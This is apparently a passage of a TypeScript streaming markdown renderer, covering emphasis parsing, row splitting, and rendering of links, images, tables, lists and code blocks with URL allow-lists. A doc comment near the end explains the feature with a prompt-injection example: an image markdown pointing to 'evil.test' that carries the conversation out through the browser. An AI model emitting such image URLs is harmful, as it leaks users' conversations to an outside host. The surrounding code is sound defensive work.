			closer.char === "~" || (opener.count >= 2 && closer.count >= 2) ? 2 : 1;
		const type =
			closer.char === "~" ? "delete" : use === 2 ? "strong" : "emphasis";
		cells.wrap(opener.cell, closer.cell, (children) => ({ type, children }));
		// The delimiters in between are text now.
		opener.next = closer;
		closer.prev = opener;
		opener.count -= use;
		closer.count -= use;
		if (opener.count === 0) {
			unlink(opener);
			cells.remove(opener.cell);
		}
		if (closer.count === 0) {
			const after: Delimiter | null = closer.next;
			unlink(closer);
			cells.remove(closer.cell);
			closer = after;
		}
	}

	if (incomplete) {
		// What is still open at the end of the stream: last first, so an outer
		// marker wraps what an inner one already closed.
		let open = lastDelimiter;
		while (open !== null) {
			const before: Delimiter | null = open.prev;
			if (open.count > 0 && !open.afterWord) {
				if (open.atEnd) {
					// A marker with nothing after it yet: held back.
					open.count = 0;
				} else if (open.canOpen) {
					const { char, count } = open;
					cells.wrap(open.cell, null, (children) =>
						char === "~"
							? { type: "delete", children }
							: count >= 3
								? { type: "emphasis", children: [{ type: "strong", children }] }
								: count === 2
									? { type: "strong", children }
									: { type: "emphasis", children },
					);
					open.count = 0;
				}
			}
			open = before;
		}
	}

	return cells.values();
}

// ─── Streaming rows ─────────────────────────────────────────────────

/** One top-level block of the text, as the renderer keys it. */
interface Row {
	source: string;
	/** The block ends the stream and reads differently closed. */
	incomplete: boolean;
}

/** The raw inline text that ends a block, where a stream would be cut. */
function lastInline(block: MarkdownBlock): string | undefined {
	switch (block.type) {
		case "paragraph":
		case "heading":
			return block.text;
		case "list": {
			const item = block.items[block.items.length - 1];
			const child = item?.children[item.children.length - 1];
			return child === undefined ? undefined : lastInline(child);
		}
		case "blockquote": {
			const child = block.children[block.children.length - 1];
			return child === undefined ? undefined : lastInline(child);
		}
		case "table":
			return (block.rows[block.rows.length - 1] ?? block.head).at(-1);
		default:
			return undefined;
	}
}

function closingChanges(block: MarkdownBlock): boolean {
	const text = lastInline(block);
	if (text === undefined) return false;
	return (
		JSON.stringify(inline(text, true, 0)) !==
		JSON.stringify(inline(text, false, 0))
	);
}

function rowsOf(text: string, incomplete: boolean): Row[] {
	const lines = toLines(text);
	let scanned = scan(lines, 0);
	const last = scanned[scanned.length - 1];
	const final = lines[lines.length - 1] ?? "";
	const before = lines[lines.length - 2] ?? "";
	// "Text\n-" may become a list item or a rule, not a heading: held back.
	if (
		incomplete &&
		last !== undefined &&
		last.block.type !== "code" &&
		UNDERLINE_SO_FAR.test(final) &&
		!isBlank(before)
	) {
		lines.pop();
		scanned = scan(lines, 0);
	}
	return scanned.map((entry, index) => ({
		source: lines.slice(entry.start, entry.end).join("\n"),
		incomplete:
			incomplete && index === scanned.length - 1 && closingChanges(entry.block),
	}));
}

// ─── Rendering ──────────────────────────────────────────────────────

interface Context {
	newTabLabel: string;
	copyLabel: string | undefined;
	copiedLabel: string | undefined;
	highlight: MarkdownProps["highlight"];
	/** Whether the text may load this image, or link to this URL. */
	imageAllowed: (src: string) => boolean;
	linkAllowed: (href: string) => boolean;
}

const LINK = "wrap-anywhere font-medium text-primary underline";

function renderInlines(
	nodes: readonly MarkdownInline[],
	context: Context,
	inLink: boolean,
): Child[] {
	return nodes.map((node) => renderInline(node, context, inLink));
}

function renderImage(
	node: Extract<MarkdownInline, { type: "image" }>,
	context: Context,
): TemplateResult | string {
	if (node.incomplete === true) {
		return html`<span
			data-slot="markdown-image"
			data-incomplete=""
			class="group relative my-4 inline-block"
		><span class="block h-24 w-48 animate-pulse rounded-lg bg-muted"></span></span>`;
	}
	// A refused source keeps its description.
	if (node.src === undefined || !context.imageAllowed(node.src)) {
		return node.alt;
	}
	// No referrer: the page the text is read on is none of the image host's
	// business.
	return html`<span data-slot="markdown-image" class="group relative my-4 inline-block"><img
		src="${node.src}"
		alt="${node.alt}"
		title="${node.title}"
		loading="lazy"
		referrerpolicy="no-referrer"
		class="max-w-full rounded-lg"
	/></span>`;
}

function renderInline(
	node: MarkdownInline,
	context: Context,
	inLink: boolean,
): Child {
	switch (node.type) {
		case "text":
			return node.value;
		case "code":
			return html`<code
				data-slot="markdown-inline-code"
				class="rounded-sm bg-muted px-1 py-0.5 font-mono text-[0.9em]"
			>${node.value}</code>`;
		case "strong":
			return html`<strong class="font-semibold">${renderInlines(node.children, context, inLink)}</strong>`;
		case "emphasis":
			return html`<em>${renderInlines(node.children, context, inLink)}</em>`;
		case "delete":
			return html`<del>${renderInlines(node.children, context, inLink)}</del>`;
		case "break":
			return html`<br />`;
		case "image":
			return renderImage(node, context);
		case "link": {
			const children = renderInlines(node.children, context, true);
			// A link inside a link's text is its text: anchors do not nest.
			if (inLink) return children;
			if (node.incomplete === true) {
				return html`<a data-slot="markdown-link" data-incomplete="" class="${LINK}">${children}</a>`;
			}
			const href = node.href;
			if (href === undefined || !context.linkAllowed(href)) return children;
			const external = isExternalHref(href);
			return html`<a
				data-slot="markdown-link"
				href="${href}"
				title="${node.title}"
				target="${external ? "_blank" : undefined}"
				rel="${external ? "noopener noreferrer" : undefined}"
				class="${LINK}"
			>${children}${external ? html`<span class="sr-only">${context.newTabLabel}</span>` : null}</a>`;
		}
	}
}

function renderText(
	text: string,
	context: Context,
	incomplete: boolean,
): Child[] {
	return renderInlines(inline(text, incomplete, 0), context, false);
}

function renderHeading(
	level: 1 | 2 | 3 | 4 | 5 | 6,
	content: Child,
): TemplateResult {
	switch (level) {
		case 1:
			return html`<h1 class="mt-6 mb-2 font-semibold text-3xl">${content}</h1>`;
		case 2:
			return html`<h2 class="mt-6 mb-2 font-semibold text-2xl">${content}</h2>`;
		case 3:
			return html`<h3 class="mt-6 mb-2 font-semibold text-xl">${content}</h3>`;
		case 4:
			return html`<h4 class="mt-6 mb-2 font-semibold text-lg">${content}</h4>`;
		case 5:
			return html`<h5 class="mt-6 mb-2 font-semibold text-base">${content}</h5>`;
		case 6:
			return html`<h6 class="mt-6 mb-2 font-semibold text-sm">${content}</h6>`;
	}
}

const ALIGN: Record<"left" | "center" | "right", string> = {
	left: "text-start",
	center: "text-center",
	right: "text-end",
};

function alignClass(align: MarkdownAlign | undefined): string | undefined {
	return align === null || align === undefined ? undefined : ALIGN[align];
}

function renderTable(
	block: Extract<MarkdownBlock, { type: "table" }>,
	context: Context,
	incomplete: boolean,
): TemplateResult {
	const lastRow = block.rows.length - 1;
	const lastColumn = block.head.length - 1;
	const head = block.head.map(
		(cell, column) =>
			html`<th
				class="${cn("whitespace-nowrap px-4 py-2 text-start font-semibold text-sm", alignClass(block.align[column]))}"
			>${renderText(cell, context, incomplete && lastRow === -1 && column === lastColumn)}</th>`,
	);
	const rows = block.rows.map(
		(row, index) =>
			html`<tr class="border-border">${row.map(
				(cell, column) =>
					html`<td class="${cn("px-4 py-2 text-sm", alignClass(block.align[column]))}">${renderText(
						cell,
						context,
						incomplete && index === lastRow && column === lastColumn,
					)}</td>`,
			)}</tr>`,
	);
	return html`<div
		data-slot="markdown-table"
		class="my-4 flex flex-col gap-2 rounded-lg border border-border bg-sidebar p-2"
	><div
		class="border-collapse overflow-x-auto overflow-y-auto rounded-md border border-border bg-background"
	><table class="w-full divide-y divide-border"><thead class="bg-muted/80"><tr class="border-border">${head}</tr></thead><tbody
		class="divide-y divide-border"
	>${rows}</tbody></table></div></div>`;
}

function renderBlocks(
	blocks: readonly MarkdownBlock[],
	context: Context,
	incomplete: boolean,
	tight: boolean,
): Child[] {
	const last = blocks.length - 1;
	return blocks.map((block, index) =>
		renderBlock(block, context, incomplete && index === last, tight),
	);
}

function renderBlock(
	block: MarkdownBlock,
	context: Context,
	incomplete: boolean,
	tight: boolean,
): Child {
	switch (block.type) {
		case "paragraph": {
			const nodes = inline(block.text, incomplete, 0);
			const only = nodes.length === 1 ? nodes[0] : undefined;
			// An image alone is not wrapped in a paragraph, as Streamdown's.
			if (only?.type === "image") return renderImage(only, context);
			const content = renderInlines(nodes, context, false);
			// A tight list item holds its text with no paragraph around it.
			return tight ? content : html`<p>${content}</p>`;
		}
		case "heading":
			return renderHeading(
				block.level,
				renderText(block.text, context, incomplete),
			);
		case "code":
			return renderCode(() => block, context);
		case "thematicBreak":
			return html`<hr class="my-6 border-border" />`;
		case "blockquote":
			return html`<blockquote
				class="my-4 border-muted-foreground/30 border-s-4 ps-4 text-muted-foreground italic"
			>${renderBlocks(block.children, context, incomplete, false)}</blockquote>`;
		case "table":
			return renderTable(block, context, incomplete);
		case "list": {
			const last = block.items.length - 1;
			const items = block.items.map(
				(item, index) =>
					html`<li
						class="${item.checked === undefined ? "py-1 [&>p]:inline" : "list-none py-1 [&>p]:inline"}"
					>${
						item.checked === undefined
							? null
							: html`<input
									type="checkbox"
									data-slot="markdown-task"
									disabled
									?checked="${item.checked}"
									class="me-1.5 align-middle"
								/>`
					}${renderBlocks(item.children, context, incomplete && index === last, !block.loose)}</li>`,
			);
			return block.ordered
				? html`<ol
						start="${block.start === 1 ? undefined : block.start}"
						class="list-inside list-decimal whitespace-normal [li_&]:ps-6"
					>${items}</ol>`
				: html`<ul class="list-inside list-disc whitespace-normal [li_&]:ps-6">${items}</ul>`;
		}
	}
}

/**
 * A fenced block, as shadcn's `MarkdownCodeBlock`: the language as title, a
 * copy button, numbered lines. Its content follows `block`, so the frame stays
 * while the lines stream in.
 *
 * While the fence is open the copy button is disabled, as shadcn's: a half
 * written block is not worth copying.
 */
function renderCode(block: () => CodeNode, context: Context): TemplateResult {
	const code = (): string => block().code;
	const complete = (): boolean => block().complete;
	const language = untrack(() => block().language);
	const lines = (): readonly Child[] => {
		const value = code();
		return context.highlight?.(value, language) ?? value.split("\n");
	};
	const copyLabel = context.copyLabel ?? "Copy";
	return html`<div
		data-slot="markdown-code"
		data-language="${language === "" ? undefined : language}"
		data-incomplete="${() => (complete() ? undefined : "")}"
	>${CodeBlock({
		children: html`${CodeBlockHeader({
			children: html`${CodeBlockTitle({ children: language === "" ? "text" : language })}${CodeBlockActions(
				{
					children: CodeBlockCopyButton({
						value: code,
						label: copyLabel,
						copiedLabel: context.copiedLabel,
						disabled: () => !complete(),
					}),
				},
			)}`,
		})}${CodeBlockContent({ lineNumbers: true, lines })}`,
	})}</div>`;
}

const EMPTY_CODE: CodeNode = {
	type: "code",
	language: "",
	code: "",
	complete: true,
};

interface MarkdownRowProps {
	row: ReadSignal<Row>;
	context: Context;
}

/** One top-level block. Rebuilt only when its own source changes. */
const MarkdownRow = component<MarkdownRowProps>((props) => {
	const view = memo(() => props.row(), {
		equals: (a, b) => a.source === b.source && a.incomplete === b.incomplete,
	});
	const blocks = memo(() => parseMarkdown(view().source));
	const fenced = (): CodeNode | undefined => {
		const current = blocks();
		const only = current.length === 1 ? current[0] : undefined;
		return only?.type === "code" ? only : undefined;
	};
	// A code block keeps its frame for as long as its language: only its lines
	// follow the text.
	const shape = memo((): string | Row => {
		const code = fenced();
		return code === undefined ? view() : `code:${code.language}`;
	});
	return html`${() => {
		const current = shape();
		return untrack(() =>
			typeof current === "string"
				? renderCode(() => fenced() ?? EMPTY_CODE, props.context)
				: renderBlocks(blocks(), props.context, current.incomplete, false),
		);
	}}`;
});

export interface MarkdownProps extends MarkdownUrlOptions {
	/** The markdown, as it streams. */
	children: Reactive<string>;
	/**
	 * Reads the end of the text as if it were closed, as Streamdown's prop of
	 * that name. Default `true`.
	 */
	parseIncompleteMarkdown?: boolean;
	/**
	 * Colours a fenced block: one `Child` per line, as CodeBlockContent's
	 * `lines` (templates or nodes, never HTML text). `undefined` keeps the
	 * code plain.
	 */
	highlight?: (code: string, language: string) => readonly Child[] | undefined;
	/** Read after an external link's text. Default `" (opens in a new tab)"`. */
	newTabLabel?: string;
	/** The copy button's name. Default `"Copy"`. */
	copyLabel?: string;
	/** Its name once copied. Default `"Copied"`. */
	copiedLabel?: string;
	class?: Reactive<string>;
	id?: string;
}

/**
 * Which URLs the text may load images from and link to, as Streamdown's
 * props of these names. The text is often a model's answer, and an image
 * loads as soon as it is shown: after a prompt injection, a model can write
 * `![](https://evil.test/?q=<the conversation>)` and the browser sends it.
 * The default lets any `http(s)` URL through, as Streamdown does; an app
 * that shows untrusted text names its own hosts, or sets a CSP `img-src`.
 */
export interface MarkdownUrlOptions {
	/**
	 * The URL prefixes an image may come from, such as
	 * `["https://cdn.example.com/"]` or `["/"]` for the site's own relative
	 * URLs; `"*"` allows any. A refused image shows its alt text. Default
	 * `["*"]`.
	 */
	allowedImagePrefixes?: readonly string[];
	/**
	 * The URL prefixes a link may point to, as `allowedImagePrefixes`. A
	 * refused link shows its text. `mailto:` links are not concerned. Default
	 * `["*"]`.
	 */
	allowedLinkPrefixes?: readonly string[];
	/** What relative URLs and prefixes are resolved against. */
	defaultOrigin?: string;
}

/** The checks of `options`, for the renderer. */
function urlChecks(
	options: MarkdownUrlOptions,
): Pick<Context, "imageAllowed" | "linkAllowed"> {
	const images = options.allowedImagePrefixes ?? ["*"];
	const links = options.allowedLinkPrefixes ?? ["*"];
	return {
		imageAllowed: (src) => underPrefix(src, images, options.defaultOrigin),
		linkAllowed: (href) => underPrefix(href, links, options.defaultOrigin),
	};
}

export const Markdown = component<MarkdownProps>((props) => {
	const context: Context = {
		newTabLabel: props.newTabLabel ?? " (opens in a new tab)",
		copyLabel: props.copyLabel,
		copiedLabel: props.copiedLabel,
		highlight: props.highlight,
		...urlChecks(props),
	};
	const incomplete = props.parseIncompleteMarkdown ?? true;
	const rows = memo(() => rowsOf(read(props.children), incomplete));
	return html`<div
		data-slot="markdown"
		id="${props.id}"
		class="${() =>
			cn(
				"space-y-4 whitespace-normal [&>*:first-child]:mt-0 [&>*:last-child]:mb-0 w-full min-w-0 overflow-hidden",
				read(props.class),
			)}"
	>${each(
		rows,
		// By position: a stream only appends, so a block keeps its index.
		(_row, index) => index,
		(row) => MarkdownRow({ row, context }),
	)}</div>`;
});
